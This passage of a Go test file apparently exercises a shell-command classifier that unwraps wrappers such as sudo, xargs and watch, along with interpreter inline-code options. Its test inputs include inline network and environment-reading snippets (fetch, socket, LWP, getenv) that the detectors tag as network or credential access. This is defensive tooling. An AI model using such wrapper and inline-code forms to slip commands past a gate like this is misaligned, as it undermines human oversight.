		{`open(F, ">out.txt")`, a("out.txt")},
		{`open(F, ">> out.txt")`, a("out.txt")},
		{`open(my $f, ">", "out.txt")`, a("out.txt")},
		{`open(my $f, ">:utf8", "out.txt")`, a("out.txt")},
		{`open(my $f, "+<", "out.txt")`, a("out.txt")},
		{`open(my $f, "<", "in.txt")`, a()},
		{`open(my $f, ">", $path)`, a()},
	} {
		e := unwrapOne(t, "perl -e "+shQuote(tc.code))
		if got := strs(e.Inline.Writes); !reflect.DeepEqual(got, tc.writes) {
			t.Errorf("%s: writes = %q, want %q", tc.code, got, tc.writes)
		}
	}
}

// TestDetectorsCompiledOnce: detectorFor returns the same compiled
// expressions on every call, and an error for a name without a detector.
func TestDetectorsCompiledOnce(t *testing.T) {
	t.Parallel()
	for _, name := range []string{"python_inline", "node_inline", "perl_inline", "ruby_inline", "generic_inline"} {
		x, errX := detectorFor(name)
		y, errY := detectorFor(name)
		if errX != nil || errY != nil || x.hosts == nil || x.hosts != y.hosts {
			t.Errorf("%s: compiled again or not at all (%v, %v)", name, errX, errY)
		}
	}
	if _, err := detectorFor("none"); err == nil {
		t.Error("a name without a detector is accepted")
	}
}

// TestUnwrapWrapperOptions: options that the entries of §6.7 leave out do not
// hide the wrapped program: newer long and short forms, and options whose
// optional value is only ever attached (xargs -i, -l, -e, --max-lines).
func TestUnwrapWrapperOptions(t *testing.T) {
	t.Parallel()
	for _, in := range []string{
		`env -a name git push`, `env --argv0=name git push`, `env --argv0 name git push`,
		`env --block-signal git push`, `env --ignore-signal=PIPE git push`, `env --default-signal=INT git push`,
		`env --list-signal-handling git push`,
		`timeout -p 5 git push`, `timeout -fk 9 5 git push`,
		`sudo -N git push`, `sudo -nB git push`, `sudo --bell --no-update git push`,
		`doas -a acme git push`,
		`xargs -i git push`, `xargs -i{} git push`, `xargs -0i git push`, `xargs -0i% git push`, `xargs --replace git push`,
		`xargs --replace=% git push`, `xargs -l git push`, `xargs -l1 git push`, `xargs -e git push`, `xargs -eEOF git push`,
		`xargs --max-lines git push`, `xargs --max-lines=1 git push`, `xargs --eof git push`, `xargs --eof=X git push`,
		`xargs --show-limits git push`,
		`watch -x -q 3 git push`, `watch -x --equexit 3 git push`, `watch -x -rCf git push`, `watch -x -s dir git push`,
		`watch -x --shotsdir=dir --no-rerun --no-color --follow git push`, `watch -x -d=permanent git push`,
	} {
		e := unwrapOne(t, in)
		if e.Program != "git" || !reflect.DeepEqual(e.Args, a("push")) || len(e.Wrappers) != 1 {
			t.Errorf("Unwrap(%q) program, args, wrappers = %q, %q, %q; want git, [push] and one wrapper", in, e.Program, e.Args, e.Wrappers)
		}
		if got := Classify(in, testScopes()["SA"], nil); got.Class != ClassPublish {
			t.Errorf("Classify(%q) class = %q, want publish", in, got.Class)
		}
	}
}

// TestUnwrapWrapperFlagClusters: a flag that changes what a wrapper does is
// read in a cluster too; the letters after an option that takes the rest of
// the word are its value.
func TestUnwrapWrapperFlagClusters(t *testing.T) {
	t.Parallel()
	for _, in := range []string{`command -pv curl`, `command -Vp curl`} {
		if e := unwrapOne(t, in); e.Program != "command" || e.Form != FormQuery {
			t.Errorf("Unwrap(%q) program, form = %q, %q; want a query", in, e.Program, e.Form)
		}
	}
	// With -x the words keep their quoting; through sh -c they are split again.
	e := unwrapOne(t, `watch -tx sh -c 'git push; ls'`)
	if e.Program != "sh" || !reflect.DeepEqual(programs(e.Inner), a("git", "ls")) {
		t.Errorf("watch -tx: program %q, inner %q; want sh with git and ls", e.Program, programs(e.Inner))
	}
	for _, in := range []string{`watch -dx 'git push; ls'`, `watch -n1 'git push; ls'`} {
		e := unwrapOne(t, in)
		if e.Program != "watch" || !reflect.DeepEqual(programs(e.Inner), a("git", "ls")) {
			t.Errorf("Unwrap(%q) program %q, inner %q; want watch with git and ls", in, e.Program, programs(e.Inner))
		}
	}
}

// TestUnwrapInterpreterOptions: an option that takes a value, before inline
// code, does not hide the code from the detectors of §6.5.
func TestUnwrapInterpreterOptions(t *testing.T) {
	t.Parallel()
	const (
		fetch  = `fetch("https://example.com")`
		socket = `import socket`
		http   = `require "net/http"`
		get    = `file_get_contents("https://example.com");`
	)
	for _, tc := range []struct{ prefix, option, code string }{
		{`python3 --check-hash-based-pycs always -c`, "-c", socket},
		{`node --input-type module -e`, "-e", fetch},
		{`node -C dev --env-file vars.txt -e`, "-e", fetch},
		{`node -p -e`, "-e", fetch},
		{`node --print --eval`, "--eval", fetch},
		{`bun --cwd app --preload ./x.ts -e`, "-e", fetch},
		{`deno -q eval`, "eval", fetch},
		{`deno -L debug eval`, "eval", fetch},
		{`deno eval --reload=x --v8-flags=--foo --env-file --unstable-kv`, "eval", fetch},
		{`ruby -X dir -e`, "-e", http},
		{`ruby --encoding UTF-8 --enable gems -e`, "-e", http},
		{`php -d display_errors=1 -r`, "-r", get},
		{`php -c php.ini -r`, "-r", get},
		{`php -nr`, "-r", get},
		{`php --define a=1 --run`, "--run", get},
		{`php -R`, "-R", get},
		{`php --process-begin`, "--process-begin", get},
	} {
		in := tc.prefix + " " + shQuote(tc.code)
		e := unwrapOne(t, in)
		if e.Form != FormInline || e.Inline == nil {
			t.Errorf("Unwrap(%q) form = %q, want inline", in, e.Form)
			continue
		}
		if e.Inline.Option != tc.option || e.Inline.Code != tc.code || !hasTag(e, TagNetwork) {
			t.Errorf("Unwrap(%q) option, code, tags = %q, %q, %q; want %q, %q with network",
				in, e.Inline.Option, e.Inline.Code, e.Tags, tc.option, tc.code)
		}
	}
	for _, in := range []string{`php -d a=1 x.php`, `node --input-type module x.js`, `ruby --encoding UTF-8 x.rb`, `php -l x.php`} {
		if e := unwrapOne(t, in); e.Form != FormFile {
			t.Errorf("Unwrap(%q) form = %q, want file", in, e.Form)
		}
	}
}

// TestUnwrapClusteredModule: python -Im NAME is python -I -m NAME.
func TestUnwrapClusteredModule(t *testing.T) {
	t.Parallel()
	for _, in := range []string{`python3 -Im pip install x`, `python3 -Impip install x`, `python3 -W ignore -um pip install x`} {
		if e := unwrapOne(t, in); e.Program != "pip" || !reflect.DeepEqual(e.Args, a("install", "x")) {
			t.Errorf("Unwrap(%q) program, args = %q, %q; want pip, [install x]", in, e.Program, e.Args)
		}
	}
	e := unwrapOne(t, `python3 -um http.server 8000`)
	if e.Form != FormModule || e.Module != "http.server" || !hasTag(e, TagNetwork) {
		t.Errorf("python3 -um http.server: form, module, tags = %q, %q, %q; want the module with network", e.Form, e.Module, e.Tags)
	}
}

// TestUnwrapRepeatedInlineCode: every -e of an interpreter that accepts
// several is scanned, and so are the options between and after them; the
// words of the script are not.
func TestUnwrapRepeatedInlineCode(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		in, code string
		tags     []string
	}{
		{`perl -e 1 -e 'use LWP;'`, "1\nuse LWP;", a(TagIndirection, TagNetwork)},
		{`perl -e 1 -MLWP`, "1", a(TagIndirection, TagNetwork)},
		{`perl -e1 -I lib -ne 'print $ENV{X}' f`, "1\nprint $ENV{X}", a(TagCredentialAccess, TagIndirection)},
		{`ruby -e 1 -e 'require "socket"'`, "1\nrequire \"socket\"", a(TagIndirection, TagNetwork)},
		{`node -e 1 -e 'fetch("x")'`, "1\nfetch(\"x\")", a(TagIndirection, TagNetwork)},
		{`osascript -e 'tell app "x"' -e 'end tell'`, "tell app \"x\"\nend tell", a(TagIndirection, TagInstall)},
		{`php -B 1 -R 'getenv("X");'`, "1\ngetenv(\"X\");", a(TagCredentialAccess, TagIndirection)},
		{`perl -e 1 f -e 'use LWP;'`, "1", a(TagIndirection)},
		{`perl -e 1 -- -e 'use LWP;'`, "1", a(TagIndirection)},
		{`python -c 1 -c 'import socket'`, "1", a(TagIndirection)}, // -c ends the options of python
	} {
		e := unwrapOne(t, tc.in)
		if e.Form != FormInline || e.Inline == nil {
			t.Errorf("Unwrap(%q) form = %q, want inline", tc.in, e.Form)
			continue
		}
		if e.Inline.Code != tc.code || !reflect.DeepEqual(e.Tags, tc.tags) {
			t.Errorf("Unwrap(%q) code, tags = %q, %q; want %q, %q", tc.in, e.Inline.Code, e.Tags, tc.code, tc.tags)
		}
	}
}
